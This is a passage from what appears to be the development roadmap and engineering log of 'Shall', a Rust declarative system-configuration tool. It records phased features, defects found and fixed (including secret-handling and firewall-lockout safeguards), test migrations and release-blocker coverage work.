deliberately-unbuildable module failed the sync loudly at exit 1 before any reboot. A sync that changes a kernel-shaped package runs `dkms autoinstall`
and fails when a module is left short of `installed`. Shall builds nothing — it drives DKMS,
which the distribution's own hook only fires for the distribution's own manager. **Exit:** a sync that changes a kernel package
rebuilds the declared out-of-tree modules and fails loudly on a module that will not build —
before the reboot.

**7h — `shall try` (XIII.11, U12). DONE 2026-07-24.** Reuses the Phase 6 images; the config is
mounted read-only and the container is `--rm`. No runtime is a refusal naming both, verified on
the real binary at exit 3. **Exit:** a config with a deliberate error is rejected by
`try` on a clean container, having touched nothing on the host; with no container runtime, `try`
refuses and names what is missing rather than running anywhere.

**7i — The ten status commands become one (XIII.8, U9). DONE 2026-07-24.** Six commands folded
into `shall check` with seven sections; the exit grep is silent and `heal` survives. `doctor
--fix`'s three repairs moved to `heal` on the owner's ruling — that is the dividing line the
whole collapse rests on: **check looks, heal acts**.

Originally scheduled last, because it breaks invocations
and because everything above adds to what it must report. **Exit:** `shall check` covers drift,
unmanaged, absent, conflicts, health and policy, and `grep -rn "Commands::\(Status\|Doctor\|
Unmanaged\|Absent\|Conflicts\|Insight\|Metrics\|Audit\)" src/` is silent. **`heal` survives —
it acts, the rest only look.**

**7j — Shall-level event hooks (XIII.13, U15). DONE 2026-07-24.** `after_sync`, `on_drift`,
`on_guard_refusal`, from `hooks/<event>` **and** `preferences.toml`, additively, each approved
separately through II.12's ledger. **Exit:** a sync that finds drift runs the
declared `on_drift` hook with the drift on stdin as JSON; a hook that exits non-zero warns and
does not fail the sync; and an undeclared event costs nothing.

**7k — `shall eval` (XIII.15, U17). DONE 2026-07-24.** Versioned JSON, no locks, repo-relative
sources so two machines diff cleanly. **Exit:** the resolved desired state prints as versioned JSON, with every
`when` decided and every bare name resolved, and the command takes no locks and changes nothing.

**7l — `git blame` for a declaration (XIII.19). DONE 2026-07-24.** `why` names the commit that
introduced the line, from git's pickaxe (`-S`), limited to the declaration files. Nothing is
written to support it. **Exit:** asking about a declared package names
the commit that introduced it, its date and its message, and the implementation reads git —
`grep` finds no new store written at sync time to support it.

**7m — The exit-code table (XIII.20, U21). DONE 2026-07-24** (`ed0d996`, `8837042`). Not a
feature; a decision applied everywhere at once. Every guard refusal funnels through
`guard::refuse` into `Error::Refused` → exit 3, from one place — the install ceiling used to
return `Error::Other` and exit 1 while its siblings exited 3. `on_guard_refusal` fires where the
refusal becomes an exit code, not inside the decision function (`9660bbf`), so evaluating the
guard in a test cannot run the developer's own hooks. **Exit:** 0/1/2/3 mean the same thing in
every command that can produce them, a guard refusal is 3 and nothing else is, and the table is
in the readme.

**Decided before 7e, not during it: user-or-system scope (XIII.17, U19). ANSWERED AND BUILT
2026-07-24** (`8c2ec0b`). The registry adapter could not be written without an answer — `HKCU`
and `HKLM` are a choice with no safe default — and what it picked is now the convention macOS
`defaults` inherits: `@scope=user|system`, defaulting to whatever the store does anyway.

**Not in this phase, and deliberately: sharing (XIII.14).** It is blocked on **U14**, the
question of what makes a vendored module safe to run once `exec:` exists. Building the
convenient half first is how this ends badly.

**7o — `firewall:` (Part XI, N1–N7). DONE 2026-07-24** (`ca9466b`). It rides K17's adapter table
rather than being five Rust backends: `backends/firewall_adapters.toml` ships **three** rows —
`ufw`, `firewalld` and `windows-defender` — parsed by the same loader a user's own row goes
through, so P7's "Windows is not a later phase" held. `Statement::Firewall` carries
`firewall:22/tcp` and `firewall:default/incoming @value=deny`; a default policy with no `@value=`
is refused by name, because a default with no value declares nothing and is the most
consequential line in a firewall.

**The session-port refusal is not a feature of this item, it is its precondition.** Shall detects
the port carrying the controlling connection and refuses any plan that would deny it — on every
path that can close a port, which N1's ruling means includes `purge-undeclared` and an unattended
`watch` tick, **the more dangerous of the two, because nobody is there to read the refusal.**
Building the backend before this check is building the lockout.

**Exit:** one config opens the same port on a Windows box and a Linux box from one line; a rule
changed out of band is reported by name rather than by file; a plan that would close the port
carrying the session is refused naming the port and the rule, from `sync`, from
`purge-undeclared`, and from a `watch` tick.

**7n — the dotfiles directory (XIII.21, U22–U25). DONE 2026-07-24** (`c7dea64`), **except the
keying, which was not built until 2026-08-06** (`Y10`) — the exit condition below was written,
marked met, and false for eleven days. See V.139.
`Statement::Dotfiles` names a tree and stands for as many declarations as it holds;
`model/dotfiles.rs` plans it, `App::plan_dotfiles` (`context.rs:824`) resolves it against this
machine, and each file is keyed individually in the `extras_lock` so the teardown is the one
every other extra uses. It links **files, never directories** (U22): a symlinked directory takes
everything the application later writes there into the git-tracked repo, and `bundle` then hands
it to whoever the backup goes to. It never decrypts (U24) — the tree has no place to write a
per-file option. **Exit:** a file added under the dotfiles tree appears at its mirrored
destination after one `sync` with no line written anywhere, a file deleted from the tree has its
link removed by the same `extras_lock` teardown every other extra uses, and a destination Shall
did not create is refused by name rather than replaced.

**7p — Declared providers: open the closed provider-lists (XIII.33; direction ruled 2026-07-25,
every constituent decision ruled 2026-07-26). NOT STARTED.** `core/snapshot.rs:528` still
hardcodes btrfs / zfs / timeshift / windows-restore into a `Vec` in `SnapshotManager::new`, of
which only the first available is ever active — the "ninth parser" shape sitting untouched in the
safety layer (XIII.23).

The owner ruled the *outcome*: every closed provider-list becomes reachable without a source
change (XIII.33). This item builds that. **There is no longer a STOP-AND-ASK half** — the four
questions that carried that label (U28, U29, U30, U38) were ruled on 2026-07-26 and are listed
below with the rest. Order is by blast radius: the mechanism, then the surfaces that cannot
destroy anything, then the two that can destroy a filesystem or leak a secret.

*The mechanism first, then one surface proves it, then the rest are schema rows:*

1. **The mechanism (U27 — build).** A `SnapshotProviderRegistry` beside `BackendRegistry`, and a
   config-driven provider read from `providers.toml` (machine-local, II.1), registered last, never
   shadowing a built-in — reuse 7a's `read_approved_definitions` and one ledger, exactly as K17's
   `setting:` adapter table did; **do not add a second approval path.** **The invariant that makes
   it safe: a capability a provider does not declare, it does not have.** `restores_running_system`
   defaults to false; a provider that does not prove live restore is `NotFromRunningSystem`, never
   `Live` (V.60). The ownership marker (S3) is a declared field, or retention is disabled for that
   provider so it never reaps a user's snapshot. **Exit:** a `providers.toml` `[[snapshot]]` for a
   filesystem Shall has no compiled-in support for (e.g. lvm) is created, listed, deleted, and — if
   it declares the capability — restored; one that omits `restores_running_system` is refused a
   live restore *by message*, not by silently doing nothing.
2. **Init systems (U36 — build).** `[[init]]` on the same mechanism; the built-in `enum
   InitSystem` becomes rows the same loader reads (the K17 move again) — the five built-ins are
   rows, a user's s6/dinit/runit is a row too. A row missing `start`/`stop` is refused, not
   half-used. **Exit:** a `service:` line drives an init Shall shipped no arm for, from a row; and
   systemd still works, driven from a row.
3. **Health checks (U31 — the ledger half only; the vocabulary half is already built).** 7f
   shipped `@health=`, and `model/health.rs::Probe::Command` already takes **any** command with
   exit 0 = healthy, so the open vocabulary exists; `probe_ok` returns false when the command
   cannot run, which is the fail-loud half. **What is missing is the trust half the ruling names:**
   a check command is argv a shared config repo can carry, so it must ride II.12's hook ledger and
   be approved by `shall lock`. It is approved by nothing today. **Exit:** an `@health=` command
   arriving with a pulled config is refused until approved, and a changed one stops the sync —
   the same two sentences a hook script gets.
4. **Notifications (U37 — no new mechanism unless ruled).** The outcome is already met by 7j's
   event hooks: a channel beyond `desktop`/`email` is a hook that shells out to `curl`. Build
   nothing new here unless U37 rules a first-class `[[channel]]` is needed; the default is to
   document the hook path. **Exit:** the docs show sending to Slack/ntfy/a webhook via an event
   hook, from one worked example.
5. **BSD backends (U26, ruled — independent of the mechanism).** FreeBSD `pkg` and OpenBSD
   `pkg_add` are ordinary backends (XIII.27); `pkg query '%n %v'` gives installed, `pkg query
   '%a'` gives the manual set. **Exit:** on a FreeBSD host `pkg:curl` installs, lists and removes,
   and `adopt` separates user-chosen packages from dependencies via `%a`.

*RULED 2026-07-26 — these four were "STOP AND ASK" until the owner ruled them; they are now BUILD,
in the ordered list at the top (items 11–14). Detail in `decisions.md`:*

- **Storage objects that destroy data (U30) — RULED.** One family (zfs/lvm/btrfs); the `remove`
  path that runs `zfs destroy` / `lvremove` goes through `app/sync/guard.rs` at the **normal** gate
  (no special escalation), and a volume is **protectable like a package**. zfs/lvm have no
  implementation yet — real new work. Build order: item 13, after the mechanism.
- **Secret providers (U38) — RULED, gate now clear.** The T-series that blocked this is settled
  (T1/T2/T5/T7), so `[[secret]]` is built — **bound by the T-series plaintext rules, and a provider
  that cannot promise them is refused, not trusted.** Build order: item 14, last and most dangerous.
- **APFS live-or-not (U29) — RULED.** macOS gets APFS, declared **create-only** (an APFS restore
  needs a recovery-mode reboot, so never `Live`, V.60). Build order: item 12.
- **Provider preference (U28) — RULED.** The active provider is chosen by a **declared priority
  list**, like package `priority` (first available in the list wins), not by capability-guessing or
  registration order. Build order: item 11.

*RULED 2026-07-26 — the "as open as Lisp" set is no longer NOT-GREENLIT; the owner ruled all four
(and widened two past their recommendations). They are Tier 4 in the ordered list (items 15–18):*

- **Parameterized modules (U32) — build; types opt-in, the user's choice per parameter.**
- **User-defined verbs (U35) — build; safe composition ungated, arbitrary-command verbs ride U33.**
- **Generated declarations (U33) — build, overriding XIII.32's refusal; AND `exec:` may do
  anything — each behind its own config key (off by default), guard/removal-preview/ledger/fail-loud
  never waived.** This amended U3 and U4.
- **`shall repl` (U34) — build if easy; single parser/resolver, never a second implementation.**

A literal embedded Lisp / scripting language was considered and **declined** (owner, 2026-07-26):
the capabilities above deliver the extensibility without a second engine or losing readable-by-
default; the one Lisp-only property (unknowable-by-reading) is exactly what U33's key opts into
when a user wants it.

**The three decrypt-mode defects — ALL FIXED 2026-07-23, with T6's ruled half, and the fix
found a data-loss defect none of them named.**

**The teardown was handed the declaration's source.** `extra_key` keyed a `link:` by its source
path, so undoing one deleted the file in the user's own dotfiles repo and left the deployed copy
in place — exactly backwards, and the S1 family again (deleting a user's file by name). A link is
keyed by its **destination** now, which also makes an edited `@target=` undo the old destination
instead of orphaning it forever. Found by reading the removal path while implementing T6, not by
a test: no test called the undo.

Each exit below is met; what the entries did not say is recorded with them in VI.2.

**The three decrypt-mode defects, all ruled 2026-07-23, all live in shipped code (VI.2):**

- **T1 — decrypt mode never backs up.** `apply_managed_content` must not call `backup_once` when
  `@decrypt` is set. **The recorded reason for T1 was wrong and the real one is worse:** the copy
  preserves the original's permission bits (`link.rs:203`), and `*.shall-backup` *is* in the
  repo's gitignore (`core/git.rs:169`) — but **nothing ever deletes the backup.** `remove`
  (`link.rs:369`) drops the target and leaves it, and `backup_once` will not overwrite it, so a
  credential's predecessor outlives the declaration permanently. **Exit:** a decrypt line whose
  target already exists writes no `.shall-backup`, and a test asserts the absence by path.
- **T2 — a `@target=` inside the config root is refused when `@decrypt` is set.** **Exit:** the
  line errors naming both paths before anything is written; the same target without `@decrypt`
  still works.
- **T5 — the plaintext is created restricted, not chmod'd after.** On Windows it gets an ACL, or
  the documentation says plainly that it gets no protection there. **Exit:** no window exists in
  which the file is readable and not yet restricted; the Windows behaviour is stated somewhere a
  user reads, whichever way it goes.

**T6 blocks none of these and should be settled before the first one lands** — if removing a
declaration restores its backup, T1's fix is smaller than it looks.

**Owed by the rulings of 2026-07-23, small and each independent of a phase:**

- ~~**The unattended-refusal set becomes a `[guard]` list (K13, reversed and generalised).**~~
  **DONE 2026-07-23.** `[guard] never_unattended`, defaulted to `["rebuild",
  "purge-undeclared"]`; the constant is deleted; the list is threaded into `schedule_config` as an
  argument, so `preferences.toml` is its one home and the check needs no config on disk to test.
  All three exit clauses are asserted, plus two the wording implies: the refusal quotes the key
  *and its current contents*, and an empty list refuses nothing. The template and
  `examples/preferences.toml` both carry the key.
- ~~**`setting:` adapters become a table, and the built-ins become rows in it (K17).**~~ **DONE
  2026-07-23.** Both exit clauses are tested: a `kwriteconfig6` store nobody shipped an enum arm
  for is driven from a row, and `gsettings` is a row in `setting_stores.toml` parsed by that same
  loader. User rows live in `custom_backends.toml`, so the adapter inherits 7a's approval instead
  of getting a second ledger entry for the same question — one `read_approved_definitions`, two
  readers. A row missing `read` or `reset` is refused rather than half-used: without a read it is
  a command that runs every sync, and without a reset removing the line would silently do
  nothing. **7e can now land one adapter at a time**, and the Windows registry is still gated on
  U19 (`HKCU` or `HKLM`), which nothing here answers.
- ~~**Two tags for one version is an error (D1).**~~ **ALREADY DONE — verified 2026-07-23, no
  code changed.** `one_release` has raised an error naming both tags since `8a63c80`
  (2026-07-20), with a test for each half of the exit condition. The register said it was
  missing; the register was three days stale.
- ~~**Format recognition is checked against real releases (D2).**~~ **DONE 2026-07-23, and it
  found two live defects** — both exactly the quiet kind the entry predicted. `MD5SUMS` (in every
  rclone release) was an executable candidate on every platform because the code read "matched
  this machine" as "did not contradict it"; `jq-linux64` (in jq's release) named no OS because
  the token matcher would not end a word on digits, so on Windows it too was an executable
  candidate. Both are fixed and both are pinned by name in the fixture. Six real releases, three
  platforms, every answer verified by hand and then **asserted** — `tests/backends/artifact/real_releases/real_releases.txt`
  is a check that can fail, not an inspection that happened once.

  **The finding it surfaced was ruled and fixed 2026-07-24.** The selector chose jq's and
  rclone's **source tarball** over a binary naming the exact machine, because the tie-break
  ranked format order above specificity even for a *detected* order. Ruled: a detected order
  yields to the machine (specificity leads), a `@formats=` the user wrote still wins outright
  (rank leads). `zip` was added to the macOS default order in the same change. The fixture's
  expectations are now the file a human would pick on every row, and both halves have unit
  tests naming the case.
- ~~**A test that `rebuild` writes no git commit (K14).**~~ **WRITTEN, NEVER RUN — verified
  2026-07-23.** It is section 12 of `docker/integration/run-in-container.sh`, and it is the
  honest shape the entry asked for: a real apt package is really removed and reinstalled, and
  **git is asked directly** (`git rev-list --count HEAD`) rather than through `shall git log`, so
  a rebuild that committed by some other route would still be caught. It also guards the two ways
  the check could pass vacuously — it requires a commit to exist first, and asserts the package
  came back. **What is owed is not the test, it is a run**: no container runtime exists on the
  development machine (Phase 6), and running it against the WSL install would install and remove
  real packages on a machine that is not disposable.

### S24 — what reading the code established, so it is not rediscovered

Established 2026-07-23 by reading the tree, before any fix. **No code was changed.**

- **The site is `src/app/sync/mod.rs:432`**, `let _ = handler.remove(…)` in the `is_install`
  branch. **The comment above it at `:404-408` argues for the bug in the document's own voice** —
  *"the remove-before-reinstall of the install path is not a removal of intent — the same package
  is reinstalled next — so it is not guarded here."* It is wrong twice: the package is not
  reinstalled next if the install fails, and *intent* was never the test. **That comment is
  deleted with the line it defends**, or it will justify the next one.
- **`watch` needs no separate fix.** Both `sync` and `watch` reach `heal()` through
  `reconcile()` (`main.rs:474`), which is already one function — the comment there records that
  `watch`'s copy used to drift and was merged for exactly this reason. One fix, both paths.
- **The `let _ =`-around-a-removal family is seven sites, and six are not this bug.**
  `appimage.rs:137` deletes a file Shall downloaded a moment earlier that failed its checksum —
  Shall's own artifact, and the discard is deliberate so the verification error survives.
  `datalock.rs:84` and `journal.rs:286` remove Shall's own lock and journal. `scheduler/mod.rs`
  `:187`, `:188` and `:333` remove generated timer, service and plist files — **not this class,
  but they do swallow a failed removal silently**, which is the fail-loud rule and belongs in
  its own entry rather than being fixed under cover of this one.
- **A test pins the bug as correct behaviour, and it is green.**
  `tests/critical_paths_tests.rs:186`, `test_journal_self_healing_logic`, is documented as
  verifying that healing *"correctly uninstalls and re-attempts"* and primes the mock with
  `brew uninstall stale-pkg`. **The suite was not silent about this path — it asserted it.**
  That test changes with the fix, and the change is part of the fix, not cleanup after it.
- **`MockExecutor::get_calls()` already exists** (`core/executor.rs:275`), so the honest test is
  available without new infrastructure: heal an interrupted `Install` and assert **no** uninstall
  command was issued. Extend to the sibling cases in the same test — an interrupted *removal*
  still removes, and a protected package's interrupted removal is still refused by the guard —
  so a fix cannot restore one branch by breaking another.
- **The per-backend remove-before-install capability is not needed to land this.** No backend
  declares it and none is known to need it; building an unused second path now would be a
  capability with no caller and no test. It is written in II.10 as the rule for when one appears.

**The build order, ruled 2026-07-23.** S24 and S25 first — VI.0 already says nothing else should
be built before them, and they are one code path seen twice. Then S26/S27, because they are what
stands between anyone and finding the next S24 on a real machine. Then the ruled work above, in
the order it appears. **K17's adapter table precedes 7e, and 7e precedes 7o.**

**Four found on 2026-07-23 that gate real-machine testing (VI.2):** **S24** (recovering an
interrupted install uninstalls the package first, past the guard) is the one that removed
something on a live host and belongs in Phase 3 with the rest of the guard work; **S25**
(`--dry-run` mutates and takes no lock) is the same code path seen from the preview side and
must be fixed with it. **S26**/**S27** (the hour-long rate-limit sleep, and a lock that waits
two minutes for it) are Phase 5, and until they are fixed every long integration run on a real
box holds the data directory hostage.

---


## The release blocker — every backend gets a real lifecycle (Q4)

**`Q4` (owner, 2026-07-27) rejected labelling untested backends "experimental"**, and said the
coverage they lack is tracked here. It was not, and that gap is why this section exists — the
ruling pointed at a document that did not carry the thing it named, which is `E31`'s shape.

The rule, and it is a rule about the project rather than the program (`V.93`): *this codebase
does things; it does not cover for not doing them.* So **a backend with no real install → list →
binary → remove round-trip in an automated gate blocks the release.** Not a caption, not a
default that scaffolds fewer managers — the coverage is the work.

**What is measurable from the repo, and now measured on every sweep.** Both harnesses compute
the backends that are in neither `canary()` (a path to a real lifecycle) nor
`no_lifecycle_reason()` (a stated reason they cannot have one), name them, and hold the count
under a **ceiling that may only go down**. On Windows, 2026-07-30, that is **15 of the 48
registered**:

```
cabal composer conda flatpak lvm mix nix opam pkg pkg_add pkgin snap spack stack zfs
```

The container harness's ceiling is **12**, measured on the openSUSE run of 2026-07-30 — the
first run after `primary_manager_image()` stopped the audit counting a distro's own manager as
uncovered, which it had been doing for every image:

```
brew emerge eopkg guix lvm paru pkg pkg_add pkgin slackpkg yay zfs
```

**The per-harness ceiling was never the whole question, and on its own it hid the worst case.**
Each sweep audits only its own registry, so a backend that exists on one platform and is excused
there is examined by *nothing*: `winget`, `choco` and `psresource` are absent from the Linux
registry entirely, so "is `winget` ever lifecycled anywhere?" was a question no gate asked. The
answer was no. Measured across the union of both registries on 2026-07-30 — **60 distinct
backends** — **20 had never completed a real lifecycle in any harness, and 12 of those were in
neither table of either one**: no coverage and no stated reason.

That is the number the blocker is about, and `Q17` (owner, 2026-07-30) ruled on how it comes
down: install and uninstall on the real machine like every other manager; privileged containers
for the storage effectors; and **an exemption must be detected at run time and named, never
assumed** — "it touches the real machine" is not a reason, because every package manager does.

**This is still a leading indicator, not the whole blocker.** A canary means the harness *could*
run a lifecycle; whether one has ever *passed* is a fact about CI history, and nothing in the
repo computes that union — the round-5 grader assembled it by hand from six job logs. Making
that union computable is the next piece, and it wants the per-run `be-life` ledgers published as
an artifact rather than left in a temp dir.

**What the coverage work found by being built.** Two defects, both invisible to every green
suite that preceded them, and both found by running the real thing rather than reasoning about
it: `psresource` was compiled on Windows only and so could not appear in the argv table that
exists to make OS-native argv visible off its own platform; and the generic dependency parser
took the first word of every line of output, which meant the first real `zypper` run in the
project's history could not install anything — it died on a `requires` cycle between
`zypper:Loading`, `zypper:Reading` and `zypper:No`. `docs/BUILDER.md`'s round-7 section carries
both in full.

**Q4's item 4 is what the ceiling enforces today:** no new backend is added until the current
set passes. Adding one without a canary or a stated reason raises the count and fails the sweep.

**The set is empty as of 2026-08-18, and the ceiling is 0.** `zfs` was the last name in it — the
one backend with no real lifecycle in any harness and no stated reason — and it now completes a
real install → list → uninstall → gone on the `storage` image, measured on CI run 32132445664:
`8 real lifecycle`, `pass=378 fail=0`. Neither of the two things that were in the way was a
defect in Shall, and neither was what the earlier text here assumed:

- **A GitHub runner already carries a ZFS module** (2.3.4), by a route other than
  `linux-modules-extra`, which was measured and ships none. A run that built the module against
  the runner's kernel headers was written, worked, and was deleted: it produced a *different*
  version from the one the host had loaded, and 2.4.3 tools against a 2.3.4 module fail
  `zpool create` outright. The image now builds its userland at the version read off
  `/sys/module/zfs/version`, so the two cannot disagree.
- **The pool has to be built on a loop device**, not on a file in the container's overlay
  filesystem — which is what the `btrfs` and `lvm` probes beside it had done since 2026-07-31.
  The `zfs` branch was the sibling that never got the treatment, and it also swallowed the error
  that would have said so.

**A ceiling of 0 needs the exemptions to name themselves, and that is the second half of this
change.** A kernel with no btrfs, no device-mapper or no ZFS module is detected in section 13c
and reported through `no_lifecycle_reason`, so a developer's machine is not failed for what its
kernel lacks; a device this run *failed to build* stays in neither table and fails the run by
name. "This machine cannot" and "this run could not" are now the difference between green and
red, which is the distinction `Q17` requires and the only thing that makes 0 enforceable rather
than decorative.

---

# Part IV — Verification

**The specific proofs, on the ubuntu image:**
- After `adopt`, the registry holds what `apt-mark showmanual` reports and not the whole
  installed set — hundreds, not thousands — and does **not** contain `libperl5.38t64`. Bounded
  against the manager's own manual count rather than against a fixed number, which moves: `Q47`
  raised it by adopting the OS-essential names that used to be commented out.
- `python3` is still installed at the end of the run.
- A large removal is refused without `--allow-mass-removal`.
- `purge-undeclared` with an unadopted machine is refused by the ratio check.

**Grammar:** a test for every error in Part II.2. Each must produce an error, not a guess.

**Resolution:** two modules declaring the same package differently → error naming both files.

**Guard:** one test per removal path in Phase 3.

**Hooks:** a changed script hash refuses under `-y`.

### #120 test-layout sweep — progress recorded 2026-10-25

The migration now has **no inline test modules anywhere under `src/`**. The last two standalone
source-side test modules moved too (2026-10-25): `backends/link_teardown_test.rs` into
`tests/backends/link/` and `backends/artifact/real_releases_test.rs` into
`tests/backends/artifact/real_releases/` (fixture travelling with it), and the library now carries
**zero** tests — `cargo test --lib` reports 0. The current batch moved **2,110 tests from 162 files** into the single `tests/main.rs`
integration suite. The sweep is finished (2026-10-25): the five `#117` sync-engine subjects got
their own mirrors, the inline-test exception table shipped empty behind a two-way gate, and all
158 flat `tests/*.rs` files moved to their classification home (see Tier 34 continuation above).
Focused verification passed
for the moved model (409), parser (169), core (440), stale-lock (26), onboarder (26),
config-parser (26), link (26), planner (25), config (18), setting (24), and NixOS (24) mirrors,
setting (24), NixOS (24), registry (23), GitHub (21), btrfs (21), artifact (81), capability (7),
proving (6), AppImage (5), dir (9), web (7), storage (14), snap (11), Go (10), firewall (10),
and shared database (9) mirrors, plus psresource (4), mise (7), VS Code (3), pip-search (4),
node-registry (2), Emacs (3), Nix (5), Homebrew (5), cleanup (9), sync (5), upgrade (5),
watch-signature (14), check (4), setup (6), settings (10), grammar options (16), grammar exec
(13), grammar errors (1), archive (9), text (4), regex-cache (4), and style (2) mirrors, plus
suite wiring, plus eval (12), adopt (12), profile-expression (12), saved-plan (12), reachable
(11), and export (9) mirrors.

The library now reports 13 tests because the moved tests are no longer compiled under
`cfg(test)`; the integration suite reports 3,019 total tests, with 3,018 passing and one
host-only `argv_drift_tests` failure caused by sandbox PATH wrappers that cannot answer help.
This layout work does not change the user-visible behavior; production edits are limited to
visibility/test seams required by the external mirror, plus the `Capped: Default` implementation
required by the repository's clippy gate.

### `C7` — ruled 2026-10-27, built 2026-10-30

**Built.** `C7` in `decisions.md`, rule in **II.70**, rationale in **V.220**. The register entry
and the spec text landed earlier (`cf8eaafd`); the code landed 2026-10-30/31, and the owner
widened the ruling in the same change: **one verb — `apply <line>` / `apply <line> --delete` —
replaces `install` and `uninstall`**, and any declaration line is in scope rather than packages
only. The work order that shaped the narrowing is the third comment on **#112**
(`issuecomment-6475969648`).

**What actually shipped, where it differs from the work order below.** `src/verbs/packages.rs`
became `src/verbs/apply.rs` and holds both directions: `handle_apply` parses every argument
through the grammar, `create` writes the lines then converges the package keys through
`handle_named`, and `delete` removes the lines then narrows the same way — `remove_one` per
resource line, through the phase's own applier. `handle_teleport` names both keys of its move;
`uninstall_as_absent` names the targets its `absent:` lines just declared; a plain
`apply --delete` names each package's ledger row (`removal_keys`), never its `priority`
resolution — *the one I have* is a ledger question, not an install one. That last one is the
difference the first draft got wrong: `delete_packages` still ended in `handle_sync`, so one
removal was a whole-machine converge, which `a_delete_does_not_reap_the_rest_of_the_machine`
caught. Thirteen tests now cover the family (5 planner, 5 `apply`, 3 `apply --delete`), and
`tests/review/planner_scope_enumeration_tests.rs` makes `PlanScope::Named` answer the scope
questions in the same table as the others.

**What differs from that work order, and why.** The package-plan call sites stayed in
`src/verbs/sync.rs` rather than moving to four files: `install`, `uninstall`, `--absent` and
`teleport` all reach the one `reconcile` through `handle_named`, so a second planning site would
be a second converge. `PlanScope::Named` carries the key set and **not** the host's backend list,
so a named removal skips the `priority` question — the key reached the plan because the user
named it, which is a statement about that manager; `runs_here` and the protection rules still
apply, because narrowing a plan never narrows a safety rail. The pending line counts the model's
`total_present()` minus the lines this run named, which is why it is right for a run that applied
nothing (an already-converged key) as well as for one that applied one. And the saved-plan
executor, which had the name `apply` first, is now `execute` — see II.70.

**Why it was ruled.** The 2026-10-26 native sweeps measured the cost of the old shape: the
sweep's own `adopt` had put 43 packages (macOS)/103 (Windows) into the model, and `install` is
"edit a line, then converge the whole configuration" (`src/verbs/packages.rs:52`, P1/S15). So
`shall -y install cargo:hexyl` ran a plan whose one change was **not** hexyl — macOS
`backends: brew` + `✓ [brew] rustup`, Windows `backends: winget` +
`✓ [winget] ImageMagick.ImageMagick` — and the harness read exit 0 as "installed for real",
then failed the listing and PATH checks against a package never installed (#112). One cause,
not ten lister bugs.

**The mechanism, settled against the code.** One mechanism, four call sites — a *filter over the
planner's existing scopes*, not a second engine:

1. `Reconcile` (`src/verbs/sync.rs:11`) gains `named: Option<HashSet<String>>`: the keys this run
   may act on. `PlanScope` (`src/app/sync/planner.rs:85`) gains `Named(keys)` answering
   `filter() → None`, `reaps() → None`, and a new `named() → Option<&HashSet<String>>` — the
   two questions a scope answers become three, so a variant cannot compile until it answers
   all three.
2. **Install side** (`planner.rs:1051 identify_needed_actions`): filter the declared map to the
   named keys *before* the fan-out, so a narrowed run asks only the named managers about the
   named packages.
3. **Removal side** (`planner.rs:811`): the `absent:` loop and the managed-drift loop are today
   both gated behind `reaps()`. `Named` keeps that gate for the global loops and runs the same
   two loops **filtered to the named keys**. Do not hand-build `Remove` graphs at the call
   sites: that is four copies of a rule the planner already owns, and the `shell`'s
   `cleanup_transient_env` hand-built graph is the shape being *avoided* here.
4. **Narrowed runs in `reconcile`** (`sync.rs:120`): keep `heal` (recovery of Shall's own
   unfinished business, not the model); keep `enforce_policy` on the narrowed desired set;
   **skip** `repositories().apply`, `dotfiles().confirm_outside_home`,
   `apply_non_package_phases`, `perform_maintenance`; narrow the bootstrap/prereq offers to the
   named managers. A missing repo fails loudly and names `shall sync` — the honest reading of
   "nothing else", and one line to revisit if it proves wrong.
5. **Call sites:** `handle_install` (packages.rs:43) resolves with `resolve_spec` (it follows
   `@requires`, the call the dry-run path already makes); `handle_uninstall` (packages.rs:567)
   passes the undeclared targets; `uninstall_as_absent` (packages.rs:641) the absent targets;
   `handle_teleport` (packages.rs:40) names **both** keys, so one plan installs the new copy and
   removes the old one. `sync`, `rollback`, `upgrade`, `heal`, `purge-undeclared` keep `Whole`.
6. **The pending line:** `Reconciled` gains `declared_total` (`total_present()` — the config's
   count, never a manager question); `handle_install` prints one line naming `sync` when it is
   smaller than what was applied.
7. **Deletions, in the same commit:** the Q34 apology function and `why_kept` if
   nothing else reads it — `grep -rn` both quiet. A failure inside a narrowed run is about what
   was asked for, so keeping the apology beside the change that makes it unreachable is keeping
   a second answer to a settled question.

**Tests first, watched failing.** Five planner tests
(`tests/app/sync/planner/a_named_scope_plans_its_keys_and_nothing_else_tests.rs`) over
`RecordingBackend`, each with a control that removes the filter — a "nothing else was planned"
test passes just as well when nothing was planned at all; and seven e2e tests in
`tests/e2e/` driving `dir:` (no root, no network, no manager) for the install and uninstall
families. All twelve are reproduced verbatim in the #112 comment; they were taken back out of
the tree so the ruling commit lands green, and re-creating them is the first move.

**Siblings left alone deliberately, and why:** `handle_schedule` (`src/verbs/declare.rs:627`)
edits a line then full-syncs — same class, but a `schedule:` is a *resource* and `Named` is
keyed on packages, so narrowing it needs resource-scoping the ruling did not describe. Filed as
**#130**, needs its own ruling. `rollback`'s whole-machine converge is correct and unchanged:
its subject is the whole config.

**Exit condition:** the nine acceptance criteria in the #112 comment, all met, and
`shall apply cargo:hexyl` on a native host applying exactly hexyl. That is also what closes
#112 — the next native run answers the lister question with no harness change, either way.

**#112 CLOSED, 2026-11-08 (run `42429598163`, HEAD `22eac0f6`).** Both native sweeps are green:
scoop `pass=316 fail=0 soft=15`, nimble `pass=309 fail=0 soft=16`, macOS native success. The
nine `list shows`, five PATH, `link rc=139` and the coverage-ceiling failures are gone, so the
exit condition above is met by the instrument it named rather than by a softened check. **The one
remaining line is a different defect and is filed rather than excused:** the `.cmd` launcher
nimble's own Windows uninstall leaves behind is a named `soft` in `removal_leaves_binary`, and
**#136** carries the measurement (nimble's uninstall returns 0, its listing drops the package,
the wrapper stays; on Linux the same version removes the symlink it wrote), the three ways out
and the resolving test. The container twin must not excuse it, and `harness-logic-test.sh`
asserts that per harness.

**Built 2026-11-08 (`#136`, C11, II.75/V.225).** The entry stopped being an excuse in **both**
harnesses: it is now the expected leftover, and the check passes only when the removal's own
output (`/tmp/itw-remove.out`, `/tmp/it-remove.out`) names the file — a manager that starts
cleaning up still passes the strict check first. The sentence itself is owed by
`SyncEngine::sync` rather than by one verb, because every removal in the program passes through
it: `sync`, `apply --delete`, `execute`, `remove-orphans`, `purge-undeclared` and `rollback`.
`tests/app/sync/a_removal_names_the_launcher_the_manager_left` pins both
directions — a removal names the file in `[bin_dir]`, an install-only run says nothing — and
`harness-logic-test.sh` now pins named -> pass and silent -> fail for each harness.

**Verified, 2026-10-31.** `cargo build --all-targets`, `cargo test --no-fail-fast` (3062
passed, 0 failed), `cargo clippy --all-targets --all-features --locked -- -D warnings`,
`rustfmt --check` and `shellcheck -S warning` are all clean, and
`cargo check --target x86_64-pc-windows-gnu --all-targets` with `-D warnings` compiles the
Windows half — the `cfg(windows)` code the local chain cannot otherwise see. Two host facts
were needed to get there, and both are environment rather than code: rustfmt lives in
